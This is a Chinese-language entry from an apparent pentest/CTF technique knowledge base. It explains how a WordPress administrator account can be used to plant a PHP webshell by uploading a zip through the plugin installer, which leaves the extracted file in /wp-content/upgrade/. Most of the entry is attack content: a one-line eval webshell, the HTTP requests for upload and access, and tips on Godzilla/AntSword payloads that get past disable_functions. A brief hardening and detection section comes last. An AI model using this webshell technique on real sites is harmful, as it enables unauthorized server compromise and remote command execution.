---
id: web-generic-file-upload-wordpress-admin-plugin-zip-upgrade-webshell
title: WordPress 后台插件上传 zip GetShell：解压落在 /wp-content/upgrade/<压缩包名>/<木马>.php，安装失败也能直接执行
type: scenario
domain: web
path: web/generic/file-upload
technique: wordpress-admin-plugin-zip-upload-upgrade-dir-webshell
tags:
- wordpress
- php
- webshell
- file-upload
- admin
- zip
- unzip
- upgrade
- ctf
- pentest
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-10'
updated: '2026-12-10'
verification:
  verified_by: verifier-V1027
  verified_at: '2026-12-10T05:03:38+08:00'
  notes: 已对照原文与图29/30/31/32/33核对：WP6.7.2后台Add New Plugin上传zzg.zip，提示No valid plugins were found即安装失败，文中明确解压路径/wp-content/upgrade/<压缩包名>/<木马>.php；哥斯拉连接成功并cat /home/flag；disable_functions下哥斯拉可执行而蚁剑不行，与卡内变体描述一致。小差异：图31失败页显示的上传文件名为run.zip而非zzg.zip，属作者多次尝试的文件命名差异，机制与路径规则一致。dedup与主题编辑器等候选均为related非同链；6.7.2为靶场环境版本非受影响区间，未设affected_versions。未复跑PoC
url: /docs/web/generic/file-upload/web-generic-file-upload-wordpress-admin-plugin-zip-upgrade-webshell/
draft: false
kb_aliases:
- WordPress 插件上传打马
- Upload Plugin GetShell
- wp-content/upgrade 木马
- 插件 zip 解压 WebShell
- No valid plugins were found 照样拿 shell
- WP 后台上马最快方式
---

## 一句话结论

拿到 WordPress 管理员后，把 `<?php eval(...);?>` 与占位目录一起打成 zip，在「插件 → 安装插件 → 上传插件」处上传：WordPress 会先把包解压到 `/wp-content/upgrade/<压缩包名>/`，即使随后因「No valid plugins were found」安装失败，解压出的 PHP 仍留在 Web 根下，直接访问 `/wp-content/upgrade/zzg/zzg.php` 即执行，是最快的后台上马方式。

## 原理

- **插件安装流程先解压后校验**：`Plugin_Upgrader` 处理上传的 zip 时，先在 `wp-content/upgrade/` 下建立以压缩包名命名的临时工作目录并解压（`unpack_package`），再检查包内是否存在带合法插件头的 PHP 文件并移动到 `wp-content/plugins/`。校验失败（例如只有一个裸木马 php）时安装流程报错，但**解压动作已经完成**，文件留在 upgrade 目录。
- **目录在 Web 根内**：`/wp-content/upgrade/...` 位于站点根目录之下，默认没有禁止 PHP 解析的规则（不同于 uploads 部分场景），因此裸 php 文件被请求时由 PHP-FPM/Apache 正常执行。
- **为什么无视报错**：报错只代表「不是合法插件、不会被安装启用」，与「文件已落地且可执行」无关；攻击者不需要插件出现在插件列表，只要知道解压路径即可。
- **为什么是最快路径**：不需要上传界面白名单、不需要改主题文件、不需要数据库写文件；管理员两次点击 + 一个 zip 即完成，且失败提示不会回滚解压结果。

## 触发条件

- 已获得 WordPress 管理员权限（弱口令、数据库改 hash、插件漏洞等）。
- 管理员具备 `install_plugins`/`upload_plugins` 能力，且未通过 `DISALLOW_FILE_MODS`/`DISALLOW_FILE_EDIT` 等常量禁用文件修改与插件安装。
- `wp-content/upgrade/` 可写，且该目录下 PHP 可被执行（默认成立）。
- 攻击者能访问站点并请求上传后的路径。

## 利用步骤

1. 本地准备目录：`zzg/zzg.php`，内容为内存马/一句话（如 `<?php eval($_POST[1]);?>`，或哥斯拉/蚁剑对应载荷）。
2. 将 `zzg` 目录压成 `zzg.zip`（包内保留一层目录名，便于预测路径）。
3. 登录 wp-admin → Plugins → Add New → Upload Plugin → 选择 `zzg.zip` → Install Now。
4. 页面可能提示 `The package could not be installed. No valid plugins were found.`，忽略即可；文件已解压到 `/wp-content/upgrade/zzg/zzg.php`。
5. 浏览器/工具访问该路径验证执行，用哥斯拉/蚁剑连接；随后把木马复制到另一个不易被覆盖的路径（同目录可能被后来者同名上传覆盖）。

## PoC

```text
zzg.zip
└── zzg/
    └── zzg.php        # <?php eval($_POST[1]);?>
```

```http
# wp-admin 插件上传（需管理员 Cookie 与 _wpnonce）
POST /wp-admin/update.php?action=upload-plugin HTTP/1.1
Host: target
Content-Type: multipart/form-data; boundary=----wp

------wp
Content-Disposition: form-data; name="pluginzip"; filename="zzg.zip"
Content-Type: application/zip

<zip bytes>
------wp--
```

```http
GET /wp-content/upgrade/zzg/zzg.php HTTP/1.1
Host: target
# 200，PHP 已执行；用 POST 参数 1 下发命令
```

原文在 WordPress 6.7.2 上按此流程上传 `zzg.zip`，访问 `/wp-content/upgrade/zzg/zzg.php` 后哥斯拉成功连接并执行 `cat /home/flag`。

## 变体与关联

- 同类上传点：主题上传（Appearance → Themes → Add New）同样先解压到 upgrade 目录；带合法插件头的 zip 则会被正式安装到 `wp-content/plugins/`。
- 其它 CMS 的插件/主题 zip 解压拿 shell 实例见 [[web-generic-file-upload-emlog-admin-plugin-zip-same-name-php-webshell]]、[[web-generic-file-upload-muyucms-plugin-template-zip-unzip-webshell]]、[[web-generic-file-upload-opensns-admin-theme-zip-upload-webshell]]。
- 上传后的执行限制：目标 `disable_functions` 禁用了 `exec/system/shell_exec/proc_open/popen/passthru` 等（原文 phpinfo 可见），但哥斯拉的载荷仍可直接执行命令，而蚁剑不行——选 WebShell 管理工具时要看其载荷依赖的函数是否被禁；必要时换用仅依赖 `eval`/文件函数的载荷。
- 关联：后台入口获取见 [[web-generic-auth-database-admin-password-hash-reset-2fa-disable]]（改 hash 登录）、[[web-generic-auth-xforwarded-for-ip-whitelist-bypass]]（XFF 绕过后台 IP 限制）。
- 边界：`DISALLOW_FILE_MODS`、禁用插件安装、upgrade 目录禁止 PHP 执行或 Web 不可达、wp-content 不可写时失效。

## 检测与防御

- **加固**：`define('DISALLOW_FILE_MODS', true);` 禁止后台安装插件/主题；管理员最小化、强制强口令与 2FA；`wp-content/upgrade` 目录禁止 PHP 执行或移出 Web 根。
- **检测**：监控 `wp-content/upgrade/` 下新增 `.php` 文件与异常的插件上传请求（`action=upload-plugin`）；审计日志中出现插件安装失败但对 upgrade 路径的访问；网站完整性扫描与 WAF 对 zip 内 php 的检测。
